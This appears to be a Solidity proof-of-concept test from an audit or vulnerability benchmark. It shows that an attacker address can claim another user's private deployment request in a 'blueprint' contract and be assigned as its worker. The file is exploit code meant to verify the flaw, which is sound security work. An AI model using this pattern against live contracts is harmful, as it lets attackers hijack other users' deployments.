// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xB0B);
        address attacker = address(0xBAD);
        _victim(user);
        _attacker(attacker);

        bytes32 pid = keccak256("private-project-l03");
        string memory prop = "base64Proposal";
        string memory url = "http://server";

        vm.prank(user);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(pid, prop, workerAddress, url);

        vm.prank(attacker);
        bool success;
        try blueprint.submitDeploymentRequest(pid, reqId) {
            success = true;
        } catch {
            success = false;
        }

        assertTrue(success, "attacker could not claim private deployment request");
        (, address dw) = blueprint.requestDeploymentStatus(reqId);
        assertEq(dw, attacker, "attacker was not assigned as worker");
    }
}
